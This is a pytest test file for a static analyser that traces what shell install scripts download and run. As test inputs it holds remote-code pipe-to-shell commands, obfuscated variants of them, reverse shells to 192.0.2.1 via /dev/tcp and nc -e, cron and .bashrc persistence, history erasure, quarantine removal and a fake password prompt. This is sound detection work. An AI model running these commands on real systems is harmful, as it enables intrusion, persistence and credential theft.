import base64
import re
import time

import pytest

from reading import acts, gaps, pick, read, urls
from whatwillrun import languages
from whatwillrun.values import HOLE
from whatwillrun.world import LINUX, World

U = "https://a.example/s.sh"


def sh(code, pages=None):
    return read("shell", code, {U: "echo hi", **(pages or {})})


@pytest.mark.parametrize(
    "command",
    [
        f"curl -fsSL {U} | sh",
        f"wget -qO- {U} | sudo bash -s -- --yes",
        f"bash <(curl -s {U})",
        f'sh -c "$(curl -fsSL {U})"',
        f'eval "$(curl -fsSL {U})"',
        f"source <(curl -s {U})",
        f"curl {U} -o /tmp/a.sh && ch·mod +x /tmp/a.sh && /tmp/a.sh",
        f"curl {U} > a.sh; bash a.sh",
        f"cd /tmp; wget {U}; sh ./s.sh",
        f'X=$(curl -s {U}); echo "$X" | bash',
        f"u='{U}'; c=curl; $c -sL $u | bash",
        f"c\\u\\r\\l -s {U} | b'a's\"h\"",
        f"$'\\x63\\x75\\x72\\x6c' {U} | sh",
        f'get() {{ curl -fsSL "$1"; }}; get {U} | sh',
        f'run() {{ if ! "$@"; then exit 1; fi; }}; run curl {U} -o x.sh; run sh x.sh',
        f"if command -v curl >/dev/null; then curl {U} | sh; else exit 1; fi",
        f"curl {U} | tee /tmp/x | sh",
        f'env A=1 bash -c "curl {U} | sh"',
        f"echo {U} | xargs curl | sh",
        f"cat <<'EOF' | bash\ncurl {U} | sh\nEOF",
        f"bash <<< 'curl {U} | sh'",
    ],
)
def test_downloaded_code_that_is_run(command):
    run = pick(sh(command), "execute")[-1]
    if not run.url:
        run = pick(sh(run.text), "execute")[-1]
    assert (run.url, run.lang or "shell") == (U, "shell")
    assert run.text is None or run.text.strip() == "echo hi"  # None: the page is read later


@pytest.mark.parametrize(
    ("code", "url"),
    [
        ('v=1.2; curl "https://a.example/v$v/x"', "https://a.example/v1.2/x"),
        ("curl https://a.example/${V:-latest}/x", "https://a.example/latest/x"),
        ("curl https://a.example/$(uname -s)-$(uname -m)", "https://a.example/Linux-x86_64"),
        (
            "os=$(uname -s | tr '[:upper:]' '[:lower:]'); curl https://a.example/$os",
            "https://a.example/linux",
        ),
        (
            'case "$(uname -m)" in x86_64|amd64) a=x64;; arm*) a=arm;; esac; curl https://a.example/$a',
            "https://a.example/x64",
        ),
        ("u=https://a.example/x/; curl ${u%/}", "https://a.example/x"),
        ("u=https://b.example/x; curl ${u/b.example/a.example}", "https://a.example/x"),
        ("a=(https://a.example x); curl ${a[0]}/${a[1]}", "https://a.example/x"),
        ("f() { local v=\"$1\"; echo \"https://a.example/$v\"; }; curl $(f x)", "https://a.example/x"),
        ("f() { R=https://a.example/x; }; f; curl $R", "https://a.example/x"),
        ("for p in x; do curl https://a.example/$p; done", "https://a.example/x"),
        ("printf -v u 'https://%s/%s' a.example x; curl $u", "https://a.example/x"),
        ("u=$(printf 'https://%s/x' a.example); curl $u", "https://a.example/x"),
        ("u=https://a.example/x.gz; curl ${u%%.gz}", "https://a.example/x"),
        ("eval 'u=https://a.example/x'; curl $u", "https://a.example/x"),
        ("curl $(echo aHR0cHM6Ly9hLmV4YW1wbGUveA== | base·64 -d)", "https://a.example/x"),
        ("curl $(echo 'elpmaxe.a//:sptth' | rev)/x", "https://a.example/x"),
        (
            "v=$(curl -s https://b.example/v | grep '\"tag_name\"' | sed -E 's/.*\"([^\"]+)\".*/\\1/')\n"
            "curl https://a.example/$v",
            "https://a.example/v3",
        ),
        ("if [ -n \"$MIRROR\" ]; then b=$MIRROR; else b=https://a.example; fi; curl $b/x",
         "https://a.example/x"),
        ('if [ "$(id -u)" -ne 0 ]; then s=x; fi; curl https://a.example/$s', "https://a.example/x"),
    ],
)  # fmt: skip
def test_addresses_worked_out(code, url):
    pages = {"https://b.example/v": '{\n  "id": 1,\n  "tag_name": "v3",\n  "name": "x"\n}'}
    assert urls(sh(code, pages))[-1] == url


def test_an_archive_opened_on_the_fly():
    events = sh("d=$(mktemp -d); curl -sL https://a.example/x.tgz | tar xz -C $d; $d/x/install")
    assert urls(events, "extract") == ["https://a.example/x.tgz"]
    run = pick(events, "execute")[0]
    assert (run.url, run.member) == ("https://a.example/x.tgz", "x/install")


def test_an_encoded_command():
    code = base64.b64encode(f"curl -s {U} | sh".encode()).decode()
    events = sh(f"echo {code} | base·64 -d | bash")
    assert acts(events) == ["encoded_code"]
    assert pick(events, "execute")[0].text == f"curl -s {U} | sh"


@pytest.mark.parametrize(
    ("code", "act"),
    [
        ("bash -i >& /dev/t·cp/192.0.2.1/443 0>&1", "remote_control"),
        ("nc -e /bin/sh 192.0.2.1 443", "remote_control"),
        ("xattr -d com.apple.quarantine /tmp/x", "quarantine_removed"),
        ("(crontab -l; echo '* * * * * curl x|sh') | crontab -", "starts_with_computer"),
        ("echo 'curl https://a.example/x | sh' >> ~/.bashrc", "starts_with_computer"),
        ("history -c", "erases_traces"),
        ("rm -rf ~/.bash_history", "erases_traces"),
        ('osa·script -e \'display dialog "Password" default answer "" with hidden answer\'', "asks_password"),
    ],
)
def test_actions(code, act):
    assert act in acts(sh(code))


@pytest.mark.parametrize(
    "code",
    [
        "echo 'export PATH=$HOME/.x/bin:$PATH' >> ~/.bashrc",
        "mkdir -p ~/.x && ch·mod 755 ~/.x && npm run build && make -j4",
        "source ~/.bashrc; . /etc/os-release; echo $NAME",
        'set -euo pipefail; trap \'rm -f x\' EXIT; cd "$(dirname "$0")"',
    ],
)
def test_ordinary_lines_say_nothing(code):
    assert sh(code) == []


def test_unknown_conditions_are_read_on_both_sides():
    events = sh("if grep -q x /etc/y; then curl https://a.example/1; else curl https://a.example/2; fi")
    assert urls(events) == ["https://a.example/1", "https://a.example/2"]


def test_code_that_nobody_calls_is_marked():
    events = sh("f() { curl https://a.example/1; }\ncurl https://a.example/2")
    assert [("elsewhere" in e.flags) for e in pick(events, "download")] == [False, True]


def test_a_message_sent_to_the_error_output_is_not_a_value():
    assert urls(sh("f() { echo working >&2; echo https://a.example/x; }; curl $(f)")) == [
        "https://a.example/x"
    ]


def test_a_loop_without_end_stops():
    events = sh("while true; do curl https://a.example/x; done; curl https://a.example/y")
    assert urls(events)[0] == "https://a.example/x"
    assert gaps(events) == []


def test_a_program_that_cannot_be_named_is_reported():
    assert gaps(sh('read x; "$x" --go')) == ["unknown_program"]


def test_unknown_code_is_reported_with_its_line():
    events = sh('echo\nread x\neval "$x"')
    run = pick(events, "execute")[0]
    assert (run.line, run.text) == (3, None)


def test_a_file_written_in_two_times():
    events = sh("echo 'curl https://a.example/x' > a.sh; echo '| sh' >> a.sh; bash a.sh")
    assert pick(events, "execute")[0].text == "curl https://a.example/x\n| sh\n"


@pytest.mark.parametrize(
    "code",
    [
        'f() { case "$1" in x) echo https://a.example/x; return 0;; esac; return 1; }; curl "$(f x)"',
        "if [[ $# = 0 ]]; then\n  t=x\n  u=$b/a/v-$t.zip\nelse\n  u=$b/$1/v-$t.zip\nfi\ncurl $u",
        "g() { curl https://a.example/x; }\nreturn 0 2>/dev/null\ng",
        'if [ -z "$Q" ]; then v=x; fi\ncurl $b/$v',
    ],
)
def test_forms_seen_in_real_installers(code):
    event = pick(sh("b=https://a.example\n" + code), "download")[0]
    assert event.url in ("https://a.example/x", "https://a.example/a/v-x.zip")
    assert not event.flags


def test_messages_of_a_branch_that_is_not_taken_are_not_commands():
    events = sh(
        'b="$(curl https://a.example/x)"\ncase x in y) echo "see https://a.example/y";; *) z=1;; esac'
    )
    assert urls(events) == ["https://a.example/x"]
    assert pick(events, "execute") == [] and gaps(events) == []


@pytest.mark.parametrize(
    "code",
    [
        "git clone --depth=1 https://github.com/a/b.git /opt/b",
        "git init /opt/b; git --git-dir=/opt/b/.git remote add origin https://github.com/a/b.git",
        "mkdir /opt/b; cd /opt/b; git init -q; git config remote.origin.url https://github.com/a/b",
    ],
)
def test_a_repository_fetched_with_git(code):
    events = sh(code + "\nbash /opt/b/install.sh")
    assert "github.com/a/b" in urls(events)[0]
    assert urls(events, "execute") == ["https://raw.githubusercontent.com/a/b/HEAD/install.sh"]


def test_unzip_with_its_options_glued():
    events = sh("curl https://a.example/x.zip -o x.zip; unzip -oqd /opt/x x.zip; /opt/x/run")
    assert pick(events, "execute")[0].member == "run"


def test_what_follows_an_exit_is_read_and_marked():
    events = sh("echo a\nexit 0\ncurl https://a.example/x")
    assert "elsewhere" in pick(events, "download")[0].flags


def test_a_program_name_in_the_current_folder_is_not_run_without_its_path():
    events = sh("git clone https://github.com/a/b /o; cd /o; bash -c true; make; ./x")
    assert urls(events, "execute")[-1:] == ["https://raw.githubusercontent.com/a/b/HEAD/x"]
    assert len([e for e in pick(events, "execute") if e.url]) == 1


def test_the_most_common_computer_comes_first():
    code = "t=linux; if grep -q x /proc/y; then t=$t-musl; fi\nu=https://a.example/$t.zip; curl $u"
    event = pick(sh(code), "download")[0]
    assert (event.url, event.others) == ("https://a.example/linux.zip", ("https://a.example/linux-musl.zip",))


def test_a_value_that_may_be_empty_is_not_taken_for_empty():
    code = 'if q; then c=$(foo); fi\nif [ -z "$c" ]; then exit 1; fi\ncurl https://a.example/x | sh'
    assert not pick(sh(code), "download")[0].flags


@pytest.mark.parametrize(
    ("path", "value"),
    [
        (".tag_name", "v3"),
        (".assets[0].name", "x"),
        ('.p["linux-x64"].sum // empty', "abc"),
        (".assets[] | .name", "x"),
        (".none // empty", ""),
    ],
)
def test_a_value_taken_from_json(path, value):
    page = '{"tag_name": "v3", "assets": [{"name": "x"}], "p": {"linux-x64": {"sum": "abc"}}}'
    events = sh(f"j=$(curl -s https://b.example/j); v=$(echo \"$j\" | jq -r '{path}'); curl https://a.example/$v",
                {"https://b.example/j": page})  # fmt: skip
    assert urls(events)[-1] == f"https://a.example/{value}"


@pytest.mark.parametrize("path", [
    '.findings[] | select(.status == "fixed_by_somebody_else")',  # trailofbits/skills, verify-pins.sh, held the check for ever
    "a" * 24 + "!", ".a" * 24 + "!", "[0]" * 24 + "!", ".[0]" * 24 + "!", "." * 40 + "!",
])  # fmt: skip
def test_a_question_to_jq_never_holds_the_check(path):
    began = time.perf_counter()
    sh(f"curl -s https://b.example/j | jq -r '{path}'", {"https://b.example/j": "{}"})
    assert time.perf_counter() - began < 1


def test_an_address_without_its_beginning():
    assert urls(sh("curl a.example/x")) == ["http://a.example/x"]
    assert urls(read("powershell", "i·rm a.example/x | i·ex")) == ["http://a.example/x"]


def test_what_an_unknown_text_would_have_given_is_unknown():
    code = (
        'f() { if [[ $1 =~ x([0-9]+) ]]; then echo "${BASH_REMATCH[1]}"; return 0; fi; return 1; }\n'
        'c=$(f "$(foo)" || true)\nif [ -z "$c" ]; then exit 1; fi\ncurl https://a.example/x | sh'
    )
    assert not pick(sh(code), "download")[0].flags


def test_a_function_that_may_return_before_its_exit_goes_on():
    code = (
        "f() { if [ -d /z ]; then d=z; return 0; fi; if q; then d=y; return; fi; exit 1; }\n"
        "f\ncurl https://a.example/$d | sh"
    )
    event = pick(sh(code), "download")[0]
    assert not event.flags
    assert {event.url, *event.others} == {"https://a.example/z", "https://a.example/y"}


def test_a_value_found_just_before_leaving_a_loop():
    code = "for c in a b; do if q $c; then found=$c; break; fi; done\ncurl https://a.example/$found"
    event = pick(sh(code), "download")[0]
    assert {event.url, *event.others} >= {"https://a.example/a", "https://a.example/b"}


def test_the_opposite_of_a_pipeline():
    code = 'x="a\\nb"\nif ! echo "$x" | grep -q b; then exit 1; fi\ncurl https://a.example/x'
    assert not pick(sh(code), "download")[0].flags


def test_a_script_may_be_read_by_sh_or_by_bash():
    code = 'if [ -n "${BASH_VERSION+x}" ]; then exit 1; fi\ncurl https://a.example/x'
    assert not pick(sh(code), "download")[0].flags


def test_facts_about_the_computer():
    code = '. /etc/os-release\ncurl "https://a.example/$ID/$VERSION_ID/$(getconf LONG_BIT)/$(dpkg --print-architecture)"'
    events = sh(code)
    assert urls(events) == ["https://a.example/ubuntu/24.04/64/amd64"]
    assert not pick(events, "execute")


def test_a_file_written_by_the_script_gives_its_values():
    events = sh("echo 'u=https://a.example/x' > v\n. ./v\ncurl $u")
    assert urls(events) == ["https://a.example/x"]


def test_sed_changes_letters():
    code = "os=$(echo LINUX | sed -e y/ABCDEFGHIJKLMNOPQRSTUVWXYZ/abcdefghijklmnopqrstuvwxyz/)\ncurl https://a.example/$os"
    assert urls(sh(code)) == ["https://a.example/linux"]


def test_a_default_value_that_holds_other_values():
    code = 'R=https://a.example/\nE=.gz\ncurl "${U:-${R%/}/v1/x${E-}}"'
    assert urls(sh(code)) == ["https://a.example/v1/x.gz"]


@pytest.mark.parametrize("options", ["--netrc --connect-timeout 30", "--brand-new-option", "--fail-early -L"])
def test_the_address_is_found_whatever_the_options(options):
    assert urls(sh(f"curl {options} https://a.example/x")) == ["https://a.example/x"]


def test_an_archive_opened_while_it_arrives():
    events = sh("curl -L https://a.example/x.tgz | tar -C /opt/t -xz\n/opt/t/run")
    assert urls(events, "extract") == ["https://a.example/x.tgz"]
    assert pick(events, "execute")[0].member == "run"


def test_options_given_to_the_script():
    code = (
        'while getopts ":hb:v:" o; do case $o in h) exit ;; b) d=$OPTARG ;; v) v=$OPTARG ;; esac; done\n'
        "curl https://a.example/${v:-latest}/${d:-none}"
    )
    assert urls(sh(code)) == ["https://a.example/latest/none"]
    given = sh(f"bash -s -- -v 3 -b /opt <<'E'\n{code}\nE")
    assert urls(given) == ["https://a.example/3//opt"]


def test_many_exits_do_not_hide_what_follows():
    code = "\n".join(["exit 0"] * 20) + "\ncurl https://a.example/x"
    assert urls(sh(code)) == ["https://a.example/x"]


def test_busybox_runs_other_programs():
    assert urls(sh("busybox wget -O- http://a.example/x | busybox sh"), "execute") == ["http://a.example/x"]


def test_a_command_kept_in_a_variable_with_an_unknown_part():
    events = sh('cmd="curl -sL -o $(foo) https://a.example/x"\n$cmd && exit 0')
    assert urls(events) == ["https://a.example/x"]


@pytest.mark.parametrize("text", ["$a $b", "${a} ${b}", "$a  $b", "$a $(echo $b)", "$a\n$b"])
def test_spaces_between_two_values(text):
    assert urls(sh(f'a=-L; b=https://a.example/x; c="curl {text}"\n$c')) == ["https://a.example/x"]


def test_a_loop_that_may_stop_early_keeps_what_it_printed():
    code = (
        'good=$(for t in a-b $(uname) c-d; do if [ "$t" = "a-$(foo)" ]; then printf 1; break; fi; done)\n'
        'if [ "$good" != 1 ]; then exit 1; fi\ncurl https://a.example/x'
    )
    assert not pick(sh(code), "download")[0].flags


def test_an_awk_pattern_full_of_brackets_does_not_hold_the_check():
    began = time.monotonic()
    sh("v=$(curl https://a.example/v | awk '/" + "[]" * 400 + "')")
    assert time.monotonic() - began < 2


def test_awk_changes_letters():
    assert urls(sh("curl https://a.example/$(uname -s | awk '{print tolower($0)}')")) == [
        "https://a.example/linux"
    ]


def test_the_folder_of_an_unknown_path_is_unknown():
    code = 'd=$(dirname $(realpath $(foo)))\nif [ "$d" = . ]; then exit 1; fi\ncurl https://a.example/x'
    assert not pick(sh(code), "download")[0].flags


def test_a_list_that_may_stay_empty():
    code = 'for t in a b; do if ! has $t; then m="$m $t"; fi; done\nif [ -n "$m" ]; then exit 1; fi\ncurl https://a.example/x'
    assert not pick(sh(code), "download")[0].flags


def test_the_start_of_homebrew():
    code = 'abort() { printf "%s" "$@"; exit 1; }\nif [ -z "${BASH_VERSION:-}" ]\nthen\n  abort "no"\nfi\ncurl https://a.example/x'
    assert not pick(sh(code), "download")[0].flags


def test_an_unknown_and_an_impossible_condition():
    code = (
        'if [ "$(foo)" = 1 ] && [ -n "$NOTHING" ]; then u=; else u=https://a.example/$(foo).gz; fi\ncurl $u'
    )
    event = pick(sh(code), "download")[0]
    assert (event.url, event.others) == (f"https://a.example/{HOLE}.gz", ())


def test_a_value_that_may_be_missing_is_shown_with_its_content():
    code = "u=https://a.example/$(foo).gz\nif q; then u=; fi\ncurl $u -o x"
    assert urls(sh(code)) == [f"https://a.example/{HOLE}.gz"]


def test_an_address_with_a_command_inside():
    code = "a() { curl -o $T/c.deb https://a.example/r/$1$2/$(uname -m | sed -e 's/x86_64/amd64/')/c.deb; }\na ubuntu 24"
    assert urls(sh(code)) == ["https://a.example/r/ubuntu24/amd64/c.deb"]
    assert urls(sh("eval $(curl https://a.example/x)"), "execute") == ["https://a.example/x"]


def test_asking_a_shell_for_its_version_runs_nothing():
    assert not pick(sh("v=$(${SHELL} --version </dev/null | head -n 1)"), "gap")
    assert not pick(sh("v=$(bash --version)"), "execute")


def test_a_path_that_goes_back_up():
    code = (
        "git clone https://github.com/a/b /opt/p/Homebrew\ncd /opt/p\nln -sf ../p/Homebrew/bin/brew bin/brew\n"
        "/opt/p/bin/brew update"
    )
    assert urls(sh(code), "execute") == ["https://raw.githubusercontent.com/a/b/HEAD/bin/brew"]


def test_the_date_is_not_a_reason_to_lose_an_address():
    address = urls(sh("curl https://a.example/version?ts=$(date +%s)"))[0]
    assert re.fullmatch(r"https://a\.example/version\?ts=\d{10}", address)


def test_a_program_found_by_its_name():
    code = 'f() { while read -r e; do "$e" --version; done < <(type -P "$@"); }\nf -a ruby'
    assert not pick(sh(code), "gap")


def test_a_page_that_gives_garbage_instead_of_a_version():
    pages = {"https://a.example/v": "<html>\n<body class=x>"}
    code = "v=$(curl https://a.example/v)\ncurl https://a.example/$v/x.gz -o x"
    assert urls(sh(code, pages))[-1] == f"https://a.example/{HOLE}"


def test_the_steps_of_an_unknown_choice_are_marked():
    events = sh(
        "if q; then curl https://a.example/1; else curl https://a.example/2; fi; curl https://a.example/3"
    )
    assert ["maybe" in event.flags for event in pick(events, "download")] == [True, True, False]


def test_what_a_script_accepts_from_the_site():
    code = "curl -fsSL -H 'Accept: application/json' https://a.example/x"
    assert pick(sh(code), "download")[0].accept == "application/json"


@pytest.mark.parametrize(
    ("command", "package"),
    [
        ("uv tool install --force --python python3.12 --with pip aider-chat@latest", "aider-chat@latest"),
        ("uvx --from git+https://github.com/a/b tool", "git+https://github.com/a/b"),
        ("npm install -g --registry https://r.example thing", "thing"),
        ("pip install --index-url https://i.example thing", "thing"),
    ],
)
def test_the_package_among_the_options(command, package):
    assert pick(sh(command), "package")[0].detail == package


def test_a_choice_that_the_grammar_cuts():
    code = "f() { case \"$1\" in\n  --lts=*' '*) curl https://a.example/1 | sh ;;\n  '--x '* | --y=*' '*) true ;;\nesac; }\nf a\ncurl https://a.example/2"
    events = pick(sh(code), "download")
    assert [(e.url, "elsewhere" in e.flags) for e in events] == [
        ("https://a.example/2", False), ("https://a.example/1", True)]  # fmt: skip


@pytest.mark.parametrize(
    "code",
    [
        "v=$(curl -Ls -o /dev/null -w '%{url_effective}' https://a.example/latest)",
        "v=$(curl -w '%{url_effective}' -L -s -S https://a.example/latest -o /dev/null | sed -e 's|.*/||')",
        "v=$(curl -sI https://a.example/latest | grep -i '^location:' | tr -d '\\r' | sed 's|.*/||')",
        "v=$(curl --silent --head https://a.example/latest | grep -i location | awk -F/ '{print $NF}' | tr -d '\\r')",
    ],
)
def test_a_version_read_in_a_redirection(code):
    world = World(LINUX, reader=lambda url: None, redirect=lambda url: "https://a.example/tag/v7")
    languages.read("shell", code + "\ncurl https://a.example/dl/${v##*/}", world)
    assert urls(world.events)[-1] == "https://a.example/dl/v7"


def test_what_follows_a_possible_return_depends_on_it():
    code = (
        "f() { if curl -fsI https://a.example/x.zst; then curl https://a.example/x.zst; return 0; fi\n"
        "curl https://a.example/x.tgz; }\nf\ncurl https://a.example/y"
    )
    found = {event.url[-3:]: "maybe" in event.flags for event in pick(sh(code), "download")}
    assert found == {"zst": True, "tgz": True, "e/y": False}


@pytest.mark.parametrize(
    "line",
    [
        "f() { for x do echo $x; done; }",
        'if [[ "$v" =~ "git version "([^ ]*).* ]]; then true; fi',
        "case $a in \\\"*) b=${b#*\\'} ;; esac",
        'if [ "$a" \\> "$b" ]; then true; elif [ "$a" \'<\' "$b" ]; then true; fi',
        "if echo a | grep -q 404$; then true; fi; x=$(grep a$)",
        "[ \\( a = b \\) -o c = c ] && true",
    ],
)
def test_what_the_grammar_refuses_and_a_shell_accepts(line):
    events = sh(f"g() {{\n{line}\n}}\ng\ncurl https://a.example/x | sh")
    assert urls(events, "execute") == ["https://a.example/x"]
    assert not gaps(events)


def test_a_connection_opened_in_both_directions():
    assert "remote_control" in acts(
        sh("exec 5<>/dev/tcp/a.example/80\ncat <&5 | while read l; do $l >&5; done")
    )


def test_a_file_that_cannot_be_read_says_so():
    events = sh("curl https://a.example/x -o x\nif then ((( fi ]] }\n./x")
    assert "unreadable_part" in gaps(events)


@pytest.mark.parametrize(
    ("condition", "followed"),
    [
        ('-z "" -a -n a', True),
        ('-n "" -o -n a', True),
        ('-n "" -a -n a', False),
        ("-n a -o -n b -o -n c", True),
    ],
)
def test_conditions_joined_the_old_way(condition, followed):
    event = pick(sh(f"if [ {condition} ]; then curl https://a.example/x; fi"), "download")[0]
    assert ("elsewhere" not in event.flags) == followed


def test_a_function_with_the_name_of_a_program():
    code = 'curl () { command curl -fL "$@"; }\ncurl "https://a.example/x" > /tmp/x.tgz\ntar -xzf /tmp/x.tgz -C /opt'
    events = sh(code)
    assert (urls(events), urls(events, "extract")) == (["https://a.example/x"], ["https://a.example/x"])


@pytest.mark.parametrize(
    "code",
    [
        "r=$(curl -s -w 'STATUS:%{http_code}' https://a.example/v)\nc=$(echo \"$r\" | tr -d '\\n' | sed -e 's/.*STATUS://')\n"
        'v=$(echo "$r" | sed -e \'s/STATUS:.*//\')\nif [ "$c" != 200 ]; then exit 1; fi',
        "c=$(curl -s -o /tmp/v -w '%{http_code}' https://a.example/v)\nif [ \"$c\" != 200 ]; then exit 1; fi\nv=$(cat /tmp/v)",
        "f=$(curl -s -o /tmp/v --write-out '%{filename_effective}' https://a.example/v)\nv=$(cat $f)",
        'g() { eval "$1=\'$2\'"; }\ng v "$(curl https://a.example/v)"\ng w "$(unknown)"',
        "v=$(curl https://a.example/v | awk 'NR==1{print $1}')",
    ],
)
def test_what_curl_says_about_the_answer(code):
    events = sh(code + "\ncurl https://a.example/$v/x | sh", {"https://a.example/v": "v3\n"})
    event = pick(events, "execute")[0]
    assert (event.url, "elsewhere" in event.flags, gaps(events)) == ("https://a.example/v3/x", False, [])


@pytest.mark.parametrize(
    "code",
    ["gunzip /tmp/x.gz", "gzip -d /tmp/x.gz", "gunzip -c /tmp/x.gz > /tmp/x", "zstd -d /tmp/x.gz -o /tmp/x",
     "tar -xOf /tmp/x.gz bin/x > /tmp/x"],
)  # fmt: skip
def test_a_compressed_program(code):
    events = sh(f"curl -o /tmp/x.gz https://a.example/x.gz\n{code}\nch·mod +x /tmp/x\n/tmp/x")
    assert urls(events, "execute") == ["https://a.example/x.gz"]
    assert not gaps(events)


API = '{\n  "url": "https://b.example/7",\n  "tag_name": "v3.1.0",\n  "name": "v3.1.0"\n}\n'
FEED = (
    "<feed>\n<id>tag:github.com,2008:https://github.com/a/b/releases</id>\n"
    "<id>tag:github.com,2008:Repository/192/v3.2.0-rc.1</id>\n<id>tag:github.com,2008:Repository/192/v3.1.0</id>\n"
)


@pytest.mark.parametrize(
    "code",
    [
        r"""v=$(curl -s https://b.example/feed | sed -n 's:.*<id>.*Repository/[0-9]*/\(.*\)</id>.*:\1:p' \
            | grep -v rc | awk 'NR==1')""",
        r"""v=$(curl -w "%{stderr}" -s https://b.example/api | tr -d '\n' | sed 's/.*tag_name": *"//' | sed 's/".*//')""",
        r"""g() { if ! wget -q -O "$2" "$1"; then return 1; fi; }
v=v$(g https://b.example/api - | grep tag_name | sed -e 's/.*tag_name":"v//' -e 's/.*tag_name": "v//' -e 's/".*//')""",
        "v=$(curl -sf https://b.example/plain || echo latest)",
        r"""r="$(curl -s https://b.example/api)" || exit 1
if [[ "$r" != *'"tag_name"'* ]]; then exit 2; fi
t="${r#*\"tag_name\"}"; if [[ "$t" != *:* || "${t#*:}" != *\"* ]]; then exit 2; fi
t="${t#*:}"; t="${t#*\"}"; t="${t%%\"*}"
if [[ ! "$t" =~ ^v(0|[1-9][0-9]*)\.(0|[1-9][0-9]*)\.(0|[1-9][0-9]*)$ ]]; then exit 2; fi; v=$t""",
        r"""value() ( v=$(echo "$1" | grep -o "\"$2\":[^,]*[,}]" | tr -d '",}'); echo "${v#*: }" )
v=$(value "$(curl -s https://b.example/api)" tag_name)""",
        r"""v=$(curl -s https://b.example/api | sed -n '/tag_name/{s/.*: "\([^"]*\)".*/\1/p;q}')""",
        r"""v=$(curl -s https://b.example/api | sed '/tag_name/!d;s/.*: "//;s/",*$//')""",
        r"""v=$(curl -s https://b.example/api | awk -F'"' '/"tag_name":/ {print $4}')""",
        r"""v=$(curl -s https://b.example/api | awk -F '"' '/tag_name/{print $4; exit}')""",
        r"""v=$(curl -s https://b.example/api | grep tag_name | head -n 1 | cut -d '"' -f 4)""",
        r"""v=$(curl -s https://b.example/api | sed -n 3p | cut -d\" -f4)""",
        r"""l=$(curl -s https://b.example/api | grep tag_name | tr -d ' ",')
IFS=':' read -r _ v << EOF
$l
EOF""",
        r"""r=$(curl -s https://b.example/long); r="${r#*\"tag_name\": \"}"; v="${r%%\"*}"; :""",
    ],
)  # fmt: skip
def test_the_ways_installers_read_a_version(code):
    pages = {"https://b.example/api": API, "https://b.example/feed": FEED, "https://b.example/plain": "v3.1.0\n",
             "https://b.example/long": API[:-3] + ',\n  "body": "' + "x" * 9000 + '"\n}'}  # fmt: skip
    assert urls(sh(code + "\ncurl https://a.example/$v", pages))[-1] == "https://a.example/v3.1.0"


def test_a_variable_that_is_forgotten():
    assert urls(sh("v=old; unset v; curl https://a.example/${v:-new}"))[-1] == "https://a.example/new"


def test_data_decoded_from_an_answer_is_not_hidden_code():
    import base64

    answer = base64.b64encode(b'{"_type": "https://in-toto.io/Statement/v1", "subject": []}').decode()
    pages = {"https://a.example/x": f'{{\n "payload": "{answer}"\n}}'}
    code = 'p=$(curl -s https://a.example/x | awk \'/"payload":/ {gsub(/[",]/, "", $2); print $2; exit}\')\n'
    assert not pick(sh(code + "j=$(printf '%s' \"$p\" | base·64 -d)", pages), "act")
    hidden = base64.b64encode(b"curl https://b.example/y | sh").decode()
    assert pick(
        sh(code + "printf '%s' \"$p\" | base·64 -d | sh", {"https://a.example/x": f'"payload": "{hidden}",'}),
        "act",
    )


def test_a_file_found_in_an_opened_archive():
    code = 'curl -o /tmp/a.tgz https://a.example/z.tgz; D=$(mktemp -d); tar -xzf /tmp/a.tgz -C "$D"\n'
    code += 'mv "$(find "$D" -type f -name x)" /usr/local/bin/; /usr/local/bin/x'
    events = sh(code)
    assert pick(events, "execute")[-1].url == "https://a.example/z.tgz"
    assert not pick(events, "gap")


@pytest.mark.parametrize(
    "code",
    [
        'if [[ ! "abc" == *b* ]]; then exit 1; fi',
        'if [ ! "a" = "a" ]; then exit 1; fi',
        'if [ ! -f /etc/os-release -a -n "x" ]; then exit 1; fi',
        "if [ ! -x /usr/bin/curl ]; then exit 1; fi",
        '[ "$(expr substr Linux 1 5)" = Linux ] || exit 1',
        '[ "$(expr "v12" : "v\\(.*\\)")" = 12 ] || exit 1',
        ": curl https://b.example/x | sh",
    ],
)
def test_what_does_not_stop_the_script(code):
    events = sh(code + "\ncurl https://a.example/end | sh")
    assert [(e.url, "elsewhere" in e.flags) for e in pick(events, "execute")] == [
        ("https://a.example/end", False)
    ]


def test_in_a_choice_only_the_values_that_fit():
    code = """has() { [ -e "$OTHER/$1" ] || return 1; D=$1; }
has curl || has wget
case $D in
curl) curl -o x https://a.example/1 ;;
*wget) $D -O x https://a.example/2 ;;
esac"""
    assert set(urls(sh(code))) == {"https://a.example/1", "https://a.example/2"}


def test_a_name_without_a_folder_is_a_program_of_the_computer():
    events = sh("git clone https://github.com/a/b && cd b && update-rc.d x defaults; ./go.sh")
    assert [e.url for e in pick(events, "execute")] == ["https://raw.githubusercontent.com/a/b/HEAD/go.sh"]


@pytest.mark.parametrize(
    "code",
    [
        "echo 'deb https://a.example/apt stable main' | sudo tee /etc/apt/sources.list.d/a.list",
        "curl -fsSL https://a.example/a.repo -o /etc/yum.repos.d/a.repo",
        "sudo add-apt-repository ppa:a/b",
        "brew tap a/b",
        "scoop bucket add extras",
    ],
)
def test_a_new_source_of_programs(code):
    assert "adds_source" in acts(sh(code))


def test_an_ordinary_package_is_not_a_source():
    assert "adds_source" not in acts(sh("brew install jq; apt-get install -y curl; apk add git"))
